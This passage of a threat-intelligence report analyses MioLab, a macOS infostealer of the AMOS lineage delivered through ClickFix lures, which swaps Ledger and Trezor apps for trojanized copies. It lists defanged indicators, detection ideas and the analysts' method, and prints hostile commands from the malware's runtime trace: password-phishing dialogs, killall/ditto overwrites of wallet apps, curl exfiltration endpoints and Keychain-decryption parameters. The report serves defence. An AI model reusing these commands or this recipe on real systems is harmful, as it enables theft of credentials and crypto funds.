seals use **SHA-1**, value `+WVLPD0cPA+zgw56hXUzblNC4d8=`; the file's SHA-256 below is a
separate IOC.)

**Confirmed negatives:** the `app.asar` is byte-for-byte genuine Ledger Live code (full
SHA-1 matches its CodeResources seal `etVcj3Vtjoa3HRBrPiQQ7kxHOrg=`) — no injected
seed/mnemonic/private-key capture, no injected fetch/XHR/eval/base64 payload, and **zero**
Dezuboh C2 IOCs in any JS (`196.251.107[.]171`, `fewfwfwfwfwf[.]info`, `/api/reports`,
`user_id=134`, the updater host, `navigator.clipboard.readText` — none present). The four
dylibs are all stock Electron; no foreign dylib, LaunchAgent, or `DYLD_INSERT_LIBRARIES`.
`NSAllowsArbitraryLoads=true` permits the cleartext-friendly updater. **Seed-phrase theft is
delegated to whatever the operator pushes through the hijacked update channel — it is not
present in this captured bundle.**

### The trojanized Trezor Suite — substitution, not injection

`stage2/trezor-suite.zip` is a single `Trezor Suite.app` (874 zip entries, standard
Electron layout). What makes it malicious is the **substitution itself**, not any injected
code:

- **Unsigned.** All 874 members contain **zero `_CodeSignature`/`CodeResources` entries**.
  The main executable `Contents/MacOS/Trezor Suite` is single-arch x86_64 (Mach-O magic
  `cffaedfe`, i.e. `MH_MAGIC_64`, **not** the `cafebabe` fat magic) with **no
  `LC_CODE_SIGNATURE`**. A genuine Trezor Suite is a *universal* (arm64+x86_64),
  Developer-ID-signed, SatoshiLabs-notarized app.
- **`.dev` variant.** Info.plist `CFBundleIdentifier = io.trezor.TrezorSuite.dev`
  (genuine release = `io.trezor.TrezorSuite`); asar package is `@trezor/suite-desktop-dev`
  v26.3.3.
- **asar integrity mismatch.** Declared `ElectronAsarIntegrity` SHA-256 (`4c951c21…aef357`)
  does not match the actual 69 MB `app.asar` (`05ca2570…8802b`) — would fail under
  integrity enforcement.
- **Build-environment tell.** ~28 firmware `.bin` images and `bin/tor/tor` are 130–132-byte
  **Git LFS pointer stubs** (`version https://git-lfs.github.com/spec/v1` / `oid sha256:…`
  / `size N`), proving the attacker rebuilt the app from a source checkout without
  `git lfs pull`, on an Intel box, lacking the SatoshiLabs signing identity, then
  Electron-packaged it unsigned.

**Verifier corrections to the original analysis (flagged):**
- "Every one of the 19 Mach-O has no `LC_CODE_SIGNATURE`" is **wrong** — 2 are signed:
  `bin/coinjoin/WalletWasabi.WabiSabiClientLibrary` carries an upstream **vendor**
  signature (Team ID `C3P22XVH2C` = zkSNACKs/Wasabi), and the `usb` prebuild's arm64 slice
  has an ad-hoc signature. These are pre-signed third-party prebuilts copied in verbatim
  and do not legitimize the app. Correct statement: **17/19 unsigned**; the load-bearing
  absence is the outer SatoshiLabs Developer-ID signature + notarization.
- "x86_64-only" is imprecise — the repacked Electron app/helpers/framework are x86_64-only,
  but the vendored `usb` prebuild is genuinely universal.

**Confirmed negatives:** raw-byte IOC scan across the full 69 MB asar (3,703 entries) and
all 19 Mach-O for the Dezuboh C2/build IOCs → **0 hits**. `dist/app.js` is clean (its
exec/eval uses are legitimate: `scutil --get ComputerName`, Squirrel auto-updater, a
protobuf.js shim). All external hosts are legitimate `*.trezor.io`/blockbook/stellar/github.
No foreign npm package, dylib, LaunchAgent, `DYLD_INSERT_LIBRARIES`, or postinstall script.
The only `killall`/`ditto` string hits are false positives (a zxcvbn password wordlist and
the `application/vnd.eclipse.ditto+json` mime-db entry). **The Trezor app code is verbatim-
clean; the trojanization is the drop-in unsigned replacement that becomes a trusted launch
surface for the `.agnt` stage or future operator-served tampered builds.**

### Data-collection paths & the 3DES routine

The stealer's collection paths are pure in-process C++ `std::filesystem` recursive copy +
`ofstream`, with all path literals XOR-decrypted at runtime (invisible to `strings`).
Recovered via Unicorn emulation (a synthetic in-memory FS driver + libc++ ABI hooks): 35
directories walked, 22 file open/read targets.

**Theft targets (observed, decrypted strings):**
- **Chromium browsers** (recursive copy of Login Data / Cookies / Web Data / Local State /
  IndexedDB / Local Storage leveldb): Chrome (+Beta/Canary/Dev/for Testing), Brave, Arc,
  Chromium, CocCoc, Edge, Opera, OperaGX, Vivaldi, Yandex.
- **Gecko browsers** (key4.db / logins.json / cookies.sqlite / cert9.db): Firefox,
  LibreWolf, SeaMonkey, Tor Browser, Waterfox, Zen.
- **Browser wallet extensions** (Chromium `Local Extension Settings/<id>`): MetaMask
  `nkbihfbeogaeaoehlefnkodbefgpgknn`, Binance `fhboh…`, Coinbase Wallet `hnfank…`,
  Phantom `bfnael…`, Trust `egjidj…`.
- **Desktop wallets / apps:** Exodus, Electrum (`Electrum/wallets`), Coinbase, and
  **`Telegram Desktop/tdata`** (session theft).
- **Apple Keychain:** `~/Library/Keychains/login.keychain-db` (parsed in-process; the
  `kych` magic is XOR-built at runtime).
- **Apple Notes:** `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`.
- **Local hidden keystore:** `~/.hlpr/.ownrid`, `~/.hlpr/.pass`,
  `~/.hlpr/.keys/<Browser> Safe Storage.txt`; staged to `/tmp/<id>/…` (incl.
  `Browsers/Chromium/Safe Storage/<Browser> Safe Storage.txt`) before the known curl exfil.

**The 3DES routine — the Keychain unwrap, not config crypto.** `CCCrypt` could not be
reached dynamically (it sits behind the keychain-blob parser, which throws on the stubbed
empty `fread`; forging a valid keychain DB was out of scope). But the parameters are
hard-coded immediates at the call sites and are unambiguous:

```
CCKeyDerivationPBKDF(alg=2 PBKDF2, prf=1 HMAC-SHA1, rounds=1000,
                     saltLen=20, keyLen=24)            -> 24-byte key
CCCrypt(op=1 decrypt, alg=2 3DES, options=1 PKCS7->CBC,
        keyLen=24)                                     -> output length-checked == 44
```

This is the **Apple macOS Keychain DB-key unwrap algorithm** — an offline
`login.keychain-db` decryptor. Using the login password captured via the fake password
dialog + `dscl . -authonly` loop (saved to `~/.hlpr/.pass`), it decrypts the Keychain
in-process — specifically the per-browser **"<Browser> Safe Storage"** AES keys, which are
in turn used to decrypt Chromium saved passwords/cookies. It is **not** generic config
crypto. No new popen/system commands appear on this path beyond the already-known set.

### Config feature flags

The build config carries an 8-byte flag array (parsed in
`build_info_t` constructor `0x10003fcdc`, stored at object offsets +200..+207). In `main`
the object base is `rbp-18136`, so `flag[i] = rbp-(17936-i)`. Gated feature blocks build
XOR-encrypted command strings on the stack and `vpxor` them against a fixed 16-byte key set
once at `0x10000363c` (dwords `[4042068353, 1556858394, 3561611895, 718884840]`); that key
decoded every gated string cleanly, confirming each mapping.

For the analyzed build, the flag array is `01 01 01 00 01 01 00 00`:

| flag | val | feature | confidence |
|---|---|---|---|
| flag[0] | 1 ON | Document filegrabber (pdf/txt/rtf); reads field1 (size cap) next | HIGH |
| flag[1] | 1 ON | Ledger Live wallet hijack (`Ledger Live`, `ledger-wallet`, `&arch=`, `x86_64`) | HIGH |
| flag[2] | 1 ON | Trezor Suite wallet hijack (`Trezor Suite`, `.zip`, `/api/download/`, `xattr -c`) | HIGH |
| flag[3] | 0 OFF | Apple Notes + Safari grabber (disabled this build) | HIGH |
| flag[4] | 1 | sub-parameter for grabber/wallet command builders (no gate; raw byte copied into cmd structs) | MEDIUM (semantic unconfirmed) |
| flag[5] | 1 ON | Fake macOS password `display dialog` | HIGH |
| flag[6] | 0 | password-dialog behavior parameter (no gate; read into a display-dialog arg) | MEDIUM (semantic unconfirmed) |
| flag[7] | 0 | reserved/unused (zero references) | HIGH |

`field1 = 256` (read at `0x10002050c`, inside the flag[0] block) is the **filegrabber max
collection size in MiB** — passed as `256*1024*1024` (the `maxFilesSize`/`bankSize` cap in
the filegrabber AppleScript).

**Important caveat:** Do-Not-Disturb / NotificationCenter suppression, the `.agnt` download
+ `com.hlpr.agent` LaunchAgent persistence, and the curl exfil to `/api/reports/upload` are
**not gated by any trailing flag** — there are no `cmpb`/`testb` guards on `-179xx` for them.
In this build these capabilities run **unconditionally**, regardless of operator flag
settings. Only six offsets are used as gates (flags 0,1,2,3,5), two as parameters (4,6),
and flag 7 is dead.

### Indicators of compromise (IOCs)

**Hashes (SHA-256):**
- `.agnt` agent (`stage2/agnt.bin`): `4e2c0396e96e3e5d763fdcba313ace876ca45333c7683a087698768ff2ea277f`
- Trojan Ledger main exe (`Ledger Wallet.app/Contents/MacOS/Ledger Wallet`): `d067af16f5c101025913410c48b5327b37e8aa236903f6b52122c164930a3cc5`
- Planted `app-update.yml`: `c383789cf9809290ae2a194ed44176e4fc36fbceb0260958e481a8562b0f16c9` (SHA-1 seal `+WVLPD0cPA+zgw56hXUzblNC4d8=`)
- Trojan Trezor main exe (`Trezor Suite.app/Contents/MacOS/Trezor Suite`): `b31e8970defc59fa7327d08db24b82e494a6fc5a2dca9054919f0505faef7d6a`

**Signing identifiers (all ad-hoc, CodeDirectory `flags=0x2`, empty CMS):**
- Agent: `macos-agent-555549449eb8e9e655a0340a9c3ccc269e59dd6c`
- Stealer (Dezuboh): `macos-stealer-v2-555549447c37d273301e3c5f9cf8d1155034eb89`
- Builder scheme: `macos-<role>-` + `55554944` (hex of ASCII "UUID") + `<own LC_UUID nodash>`
- Trojan Ledger: `com.ledger.live` (ad-hoc, masquerading bundle named "Ledger Wallet")
- Trojan Trezor: `io.trezor.TrezorSuite.dev`, unsigned, asar integrity declared `4c951c21…aef357` vs actual `05ca2570…8802b`

**Hosts / endpoints:**
- C2 / operator panel: `http://196.251.107[.]171:3000`, `https://fewfwfwfwfwf[.]info`
- Hijacked Ledger updater feed (new): `https://miov2iaiaoubqosiqoiajwowiwjso[.]online`
- Exfil endpoint: `POST /api/reports/upload` (fields `user_id=134`, `build_tag=Dezuboh`)
- Wallet-trojan download endpoint: `/api/download/`

**On-host artifacts:**
- LaunchAgent persistence label: `com.hlpr.agent` (installed by the stealer)
- Hidden directory: `~/.hlpr/` — `.ownrid`, `.pass` (captured login password), `.keys/<Browser> Safe Storage.txt`
- Staging directory: `/tmp/<id>/…`
- Trojanized apps dropped into `/Applications/` (`Ledger Live` / `Trezor Suite`) after killing the genuine signed apps and clearing quarantine (`xattr -c`)

---

## Attribution & context

This is a **ClickFix / pastejacking** delivery of an **AMOS-class (Atomic macOS Stealer)
lineage** infostealer. The mechanics line up precisely with public reporting on AMOS-variant
ClickFix campaigns through 2025–2026: a fake "fix this error" lure, an obfuscated `curl | bash`
that downloads a binary, **`xattr -c` to strip quarantine**, `chmod +x`, execute; the payload
then steals Keychain, browser credentials/cookies, crypto wallets, and system info. The build
timing also coincides with Apple shipping **anti-ClickFix paste warnings in macOS Tahoe 26.4**
(Terminal delays + warns on commands pasted from a browser) — and with attackers' documented
pivot toward non-Terminal execution paths (e.g. Script Editor) to dodge those warnings.

![The MioLab operator panel login page served from the C2 ("MioLab Access", Russian)](images/fig3-miolab-panel.png)
*Figure 3 — The live MioLab operator panel login (`196.251.107[.]171:3000`): "MioLab Access" / "MioLab — Вход", with `/api/login` + `/api/verify-2fa`.*

**Family — confirmed: MioLab (aka "Nova").** The live C2 panel at `196.251.107[.]171:3000`
(`fewfwfwfwfwf[.]info` via Cloudflare) serves a Russian-language login page branded **"MioLab
Access" / "MioLab — Вход"** (`/api/login`, `/api/verify-2fa`). MioLab/Nova is a documented macOS
stealer **Malware-as-a-Service**, and every independently-recovered detail matches its public
profile: ClickFix delivery, a universal Intel+Apple-Silicon C/C++ payload, a one-click **builder
where operators stamp in their own server credentials** (explaining the per-sample `user_id` /
`build_tag` config), an enterprise panel with **team APIs and 2FA**, document/browser/Keychain
theft, and **200+ crypto-wallet targets including hardware-wallet (Ledger/Trezor) app hijacking** —
which this analysis observed directly in the runtime trace. (The binary's own signing identifier is
`macos-stealer-v2`, i.e. MioLab's internal name for the v2 payload.) Delivery here used a Google
Sites lure; MioLab has also been reported delivered via a cloned **Claude Code documentation site**.

Selected public references:

- CyberSecurityNews — *MacOS Stealer MioLab Adds ClickFix Delivery, Wallet Theft and Team API Tools*: https://cybersecuritynews.com/macos-stealer-miolab/
- LevelBlue/SpiderLabs — *"Say My Name": How MioLab is building a macOS Stealer Empire*: https://www.levelblue.com/blogs/spiderlabs-blog/say-my-name-how-miolab-is-building-macos-stealer-empire
- SecurityOnline — *Inside MioLab, the Professional MaaS Hijacking macOS and Hardware Wallets*: https://securityonline.info/miolab-macos-malware-maas-crypto-theft-apple-notes/
- gbhackers — *MioLab macOS Stealer Expands With ClickFix, Wallet Theft, Team APIs*: https://gbhackers.com/miolab-macos-stealer/

Broader ClickFix / AMOS-lineage context:

- Microsoft Security Blog — *ClickFix campaign uses fake macOS utilities lures to deliver infostealers* (2026-05): https://www.microsoft.com/en-us/security/blog/2026/05/06/clickfix-campaign-uses-fake-macos-utilities-lures-deliver-infostealers/
- Jamf Threat Labs — *ClickFix Malware Uses macOS Script Editor to Deliver Atomic Stealer*: https://www.jamf.com/blog/clickfix-macos-script-editor-atomic-stealer/
- The Hacker News — *New Atomic macOS Stealer Campaign Exploits ClickFix* (2025-06): https://thehackernews.com/2025/06/new-atomic-macos-stealer-campaign.html
- Malwarebytes/ThreatDown — *Atomic Stealer now using clipboard hijacking to target Macs*: https://www.threatdown.com/blog/atomic-stealer-now-using-clipboard-hijacking-to-target-macs/
- Sophos — *Why AMOS matters: the macOS malware stealing data at scale*: https://www.sophos.com/en-us/blog/why-amos-matters-the-macos-malware-stealing-data-at-scale
- Bitdefender — *The scam that tricks you into infecting your own Mac*: https://www.bitdefender.com/en-us/blog/hotforsecurity/the-clickfix-scam-infect-your-own-mac
- CyberPress — *Apple's macOS Tahoe introduces protection against ClickFix attacks*: https://cyberpress.org/apples-macos-tahoe-introduces/

---

## Indicators of Compromise (IOCs)

*Defanged. Refang before use in tooling.*

### Network

| Type | Value | Notes |
|---|---|---|
| Lure URL | `hxxps://sites.google[.]com/view/29125/help/meet-troubleshoot-audio` | Google Sites lure |
| Embedded lure domain | `audiotroubleshooting[.]xyz` | Whole-page embed; Cloudflare-fronted Next.js; 404 at investigation time |
| Lure domain IPs | `172.67.160[.]44`, `104.21.9[.]137` | Cloudflare (origin hidden) |
| Payload/staging host | `hxxp://209.99.191[.]32` | Apache/2.4.52 (Ubuntu), **open dir listing**, plain HTTP |
| Staging URLs | `hxxp://209.99.191[.]32/troubleshoot`, `/Dezuboh`, `/Biyete`, `/Fanave` | loaders + stealers |
| **Exfil C2 (from decrypted config)** | `hxxp://196.251.107[.]171:3000` | **live** MioLab panel ("MioLab Access", ru); direct origin |
| **Exfil C2 domain (from config)** | `fewfwfwfwfwf[.]info` | same panel via Cloudflare (`104.21.39[.]123`, `172.67.145[.]70`) |
| Exfil endpoint (loot upload) | `POST /api/reports/upload` | multipart: `user_id`, `build_tag`, `report_file=@<zip>` |
| Trojanized wallet bundles | `GET /api/download/app-bundle?name={ledger-wallet,trezor-suite}&user_id=&arch=` | overwritten into `/Applications` |
| Second-stage agent | `GET /api/agent/download` | dropped as `.agnt`, persisted via LaunchAgent |
| Panel auth endpoints | `/api/login`, `/api/verify-2fa` | MioLab operator panel (2FA) |
| **Hijacked Ledger updater feed** | `hxxps://miov2iaiaoubqosiqoiajwowiwjso[.]online` | planted in the trojan Ledger's `app-update.yml` (`mio` = MioLab) |
| RAT C2 (agent tasks) | `196.251.107[.]171:3000` / `fewfwfwfwfwf[.]info` | `.agnt` reverse-shell host/port arrive as C2 task data |

### Files / hashes

| File | Size | SHA-256 | MD5 |
|---|---|---|---|
| `troubleshoot` (loader) | 107 | `3f50197a39bb0ae0dc78ba6915a6c6f5b1c95b1f738b2d7e2ccbdaeb219dea4e` | `26475a6e5cbc88c07778db14f98ab4bb` |
| `Biyete` (loader) | 103 | `ae125ef81cf171bc8b0f6baa7d699136dcf8935a777d512b23b9706a3a016802` | `15529c2c3da337d5ea055b87bc416061` |
| `Dezuboh` (stealer) | 723072 | `a91d954fa5a9a1f167625e7ac8314a481e32a9dbee4635533b52be21be4e508b` | `6dd0a512e4e25d256c19f3b41b6fa3b9` |
| `Fanave` (stealer) | 750400 | `f284297b7bf551617553a9c19f101b3aa55f94e3fb60cab2e596e4c287908281` | `2e038a38cdf34371d2b64ddd92b971c0` |
| `.agnt` (RAT, stage-2) | 330032 | `4e2c0396e96e3e5d763fdcba313ace876ca45333c7683a087698768ff2ea277f` | — |
| trojan Ledger main exe | — | `d067af16f5c101025913410c48b5327b37e8aa236903f6b52122c164930a3cc5` | — |
| trojan Ledger `app-update.yml` | 117 | `c383789cf9809290ae2a194ed44176e4fc36fbceb0260958e481a8562b0f16c9` | — |
| trojan Trezor main exe | — | `b31e8970defc59fa7327d08db24b82e494a6fc5a2dca9054919f0505faef7d6a` | — |

### Host artifacts

- Mach-O `LC_UUID`: `C2965308-721D-3B5C-A50A-CD490B8B848F` (shared by both stealers)
- Ad-hoc code-signing identifier: `macos-stealer-v2-555549447c37d273301e3c5f9cf8d1155034eb89`
- Execution from `$TMPDIR` of a freshly downloaded, just-`chmod +x`'d Mach-O
- `xattr -c` immediately followed by `chmod +x` and execution of the same path
- Random 6–7 character payload/loader filenames
- `system("killall Terminal 2>/dev/null")` issued by a just-launched binary
- AppleScript dialog text: *"You need to configure system settings before running … password."*
  and *"Your Mac does not support … application. Try reinstalling or downloading version …"*
- Config-decryption constant: rolling-XOR key `0x248E2E4DC51184CD` (for `Dezuboh`/`Fanave`;
  the key is the first 8 bytes of `_g_serialized_build_info`, so it varies per build)

### Dropped files / persistence / behaviors (from the runtime trace)

- **Persistence:** LaunchAgent **`com.hlpr.agent.plist`** (label `com.hlpr.agent`) loaded via `launchctl load`
- **Dropped:** hidden agent **`.agnt`** (from `/api/agent/download`); `ledger-wallet.zip`, `trezor-suite.zip`; a `<staging>.zip` loot archive
- **Wallet hijack:** `killall -9 'Ledger Live' / 'Ledger Wallet' / 'Trezor Suite'` then `ditto -x -k '<wallet>.zip' /Applications` (overwrites the legit apps)
- **Password phish/validate:** `osascript … display dialog … with hidden answer` looped with `dscl . -authonly '<user>' '<pass>'`
- **Anti-forensics:** `killall Terminal`, `killall NotificationCenter`, and `defaults -currentHost write …com.apple.notificationcenterui doNotDisturb -boolean true` (force Do-Not-Disturb)
- **Document grab:** `osascript` "filegrabber" duplicating pdf/txt/rtf from Desktop/Documents/Downloads (≤256 MB) then `ditto -c -k` to a zip
- **Hidden keystore dir:** `~/.hlpr/` — `.ownrid`, `.pass` (captured login password), `.keys/<Browser> Safe Storage.txt`; staging under `/tmp/<id>/`
- **Keychain unwrap:** in-process `CCKeyDerivationPBKDF`(PBKDF2/HMAC-SHA1, 1000, salt 20, key 24) → `CCCrypt`(3DES-CBC) on `~/Library/Keychains/login.keychain-db` (output length-checked == 44)
- **Collection targets (decrypted paths):** Chromium (Chrome/Brave/Arc/Edge/Opera/Vivaldi/Yandex…), Gecko (Firefox/LibreWolf/Tor/Zen — key4.db/logins.json), wallet extensions (MetaMask `nkbihfbeogaeaoehlefnkodbefgpgknn`, Phantom, Coinbase, Binance, Trust), desktop wallets (Exodus, Electrum, Coinbase), `Telegram Desktop/tdata`, Apple Notes `NoteStore.sqlite`
- Full ordered command trace: see `behavior_commands.txt` / `behavior_trace.json`; stage-2 detail in `artifacts/stage2/`

---

## Detection & hunting ideas

**Endpoint / EDR (behavioural):**

- A shell process whose command line contains both `curl`/`-fsSL` and `bash -c "$(`
  (download-and-eval). Pair with a comment (` # `) padded with `coreaudiod` /
  `system_profiler` / `osascript` / `x-apple.systempreferences`.
- The sequence **`xattr -c <path>` → `chmod +x <path>` → execute `<path>`** where `<path>` is
  under `$TMPDIR` / `/var/folders/…/T/`. This trio is high-signal for ClickFix on macOS.
- A newly written Mach-O in `$TMPDIR` that executes and immediately spawns `osascript`
  (password dialog), `security` (Keychain), `sqlite3` (browser DBs), and `curl` (exfil).
- Process invoking `osascript` to display a dialog requesting the user's password
  ("…needs your password…"), especially shortly after a browser/Terminal interaction.
- **`dscl . -authonly` invoked by a non-login GUI/agent process** (password-validation loop).
- **`ditto -x -k <download>.zip /Applications`** preceded by `killall -9 'Ledger Live'` /
  `'Ledger Wallet'` / `'Trezor Suite'` — hardware-wallet app replacement.
- `defaults -currentHost write …notificationcenterui doNotDisturb -boolean true` +
  `killall NotificationCenter` from a non-interactive process.
- New `LaunchAgent` with label/file **`com.hlpr.agent`**, or a hidden executable named **`.agnt`**
  in the user dir; `launchctl load` of an unsigned agent plist.
- Outbound `curl` to `*/api/reports/upload` (multipart `user_id`/`build_tag`/`report_file`),
  `*/api/download/app-bundle`, or `*/api/agent/download`.

**Code-signing / file scanning:**

- Mach-O with code-signing identifier matching `macos-stealer-v2-*` (regex
  `macos-stealer-v2-[0-9a-f]{40}`).
- Ad-hoc-signed (`flags & 0x2`) Mach-O carrying entitlement
  `com.apple.security.temporary-exception.files.absolute-path.read-only` = `/` **together with**
  `get-task-allow=true` and the XCTest mach-lookup template — a suspicious combination for a
  non-developer binary.
- Mach-O whose `__TEXT,__cstring` is implausibly tiny relative to `__text` (string encryption).

**Network:**

- Block / alert on the IOCs above. Hunt for plain-HTTP `GET` of short, random,
  extension-less filenames from a bare IP, followed by a larger Mach-O download from the same host.
- Google Sites pages using a "whole page embed" (`data-url=`) pointing at a freshly registered
  `.xyz`/look-alike domain.

---

## Guidance for end users / IT

- **Never paste a command from a web page into Terminal** (or Script Editor, or the Run dialog)
  to "fix" or "verify" anything. No legitimate Google/Apple support flow asks for this.
- A trailing `#` in a "fix" command, or a `curl … | bash` / `bash -c "$(curl …)"`, is a red flag.
- Keep macOS updated — Tahoe **26.4+** warns when you paste a command from a browser into Terminal.
- If a command was run: assume **Keychain, browser passwords/cookies, and any crypto wallets are
  compromised**. Rotate all passwords from a clean device, revoke browser sessions, move crypto
  funds using a known-good device, and reimage if in doubt. Check `$TMPDIR` / `/var/folders/…/T/`
  for a stray executable and login items / LaunchAgents for persistence.

---

## Appendix — analysis methodology (reproducible, safe)

All artifacts were pulled to disk and inspected **without execution**, on a Linux sandbox:

```bash
# Retrieve (to a file — NEVER pipe to a shell)
curl -fsSL hxxp://209.99.191[.]32/troubleshoot -o troubleshoot.txt        # stage-2 loader
curl -fsSL hxxp://209.99.191[.]32/Dezuboh      -o Dezuboh.bin             # stealer (do NOT chmod +x / run)

# Identify
file Dezuboh.bin ; sha256sum Dezuboh.bin
llvm-objdump --macho --all-headers Dezuboh.bin        # load cmds, build version, UUID, signature
llvm-objdump --macho --arch=x86_64 --lazy-bind Dezuboh.bin   # import surface (CCCrypt, popen, fork…)
llvm-objdump --macho --arch=x86_64 --section-headers Dezuboh.bin  # tiny __cstring → encrypted strings

# Code signature → ad-hoc flag, identifier, embedded entitlements (parsed from the SuperBlob)

# Config crack: emulate main under Unicorn (hook CCCrypt/PBKDF/libc; trap-emulate 256-bit AVX
# moves that Unicorn's TCG can't run), recover the build_info_t rolling-XOR, then decode directly:
python3 decode_config.py Dezuboh.bin     # -> full plaintext config (C2, dialogs, extensions)
python3 decode_config.py Fanave.bin      # -> identical except "name"

# Behavioural trace: full emulation with a libc++ std::string/iostream/filesystem model + canned
# popen() output, so the malware builds and reveals every shell command it would run on a victim:
python3 emu2.py 40000000                 # -> behavior.json / behavior_commands.txt
```

All execution was **emulated** (Unicorn) in the Linux sandbox; no macOS Mach-O or app was ever run
natively (no `chmod +x`, no launch). The second-stage `.agnt` agent and the trojanized Ledger/Trezor
bundles **were** retrieved from the C2 and analyzed **statically** (the agent additionally under
Unicorn) — they were never executed. The deep stage-2 dissection was run as a multi-agent workflow
(parallel analysis → adversarial verification → synthesis); detail files are under `artifacts/stage2/`
and `artifacts/stage2_consolidated.md`.

**What is confirmed (direct observation):** the full delivery chain and all commands; Mach-O
identity, build version, UUID; ad-hoc signature + `macos-stealer-v2` identifier; entitlements;
import surface; **the complete decrypted configuration of both samples** via the recovered
rolling-XOR; **the full runtime command trace** (recon, the `osascript`+`dscl` password phish, the
filegrabber, `ditto` staging, the `curl` exfil endpoints, Ledger/Trezor app hijack, `.agnt` +
`com.hlpr.agent` persistence, Do-Not-Disturb, decoy error); the meaning of `field0`=`user_id`(134)
and `name`=`build_tag`; the **MioLab** panel branding on the live C2; the open-directory campaign
linkage with the proven shared-stub/per-name-config relationship between `Dezuboh`/`Fanave`; the
`.agnt` RAT's reverse-shell + clipper capabilities and same-builder identity; the trojan-Ledger
hijacked-updater mechanism (`app-update.yml` → `miov2…[.]online`, sealed into its re-signature) and
the trojan-Trezor unsigned-substitution; the decrypted **collection paths**; and the **3DES =
Keychain DB-key unwrap** purpose (from hard-coded call-site parameters).

**What remains inferred / unconfirmed-by-execution:** the precise semantics of feature-flag bytes
[4] and [6] (used as command parameters, not gates); the seed-theft payload the hijacked Ledger
updater would *serve* (not present in the captured bundle — delivered later through the feed); and
the `CCCrypt` keychain unwrap was read from static call-site immediates rather than driven
dynamically (the in-memory keychain parser throws on the emulator's stubbed `fread`, so a forged
`login.keychain-db` would be needed to observe it live).
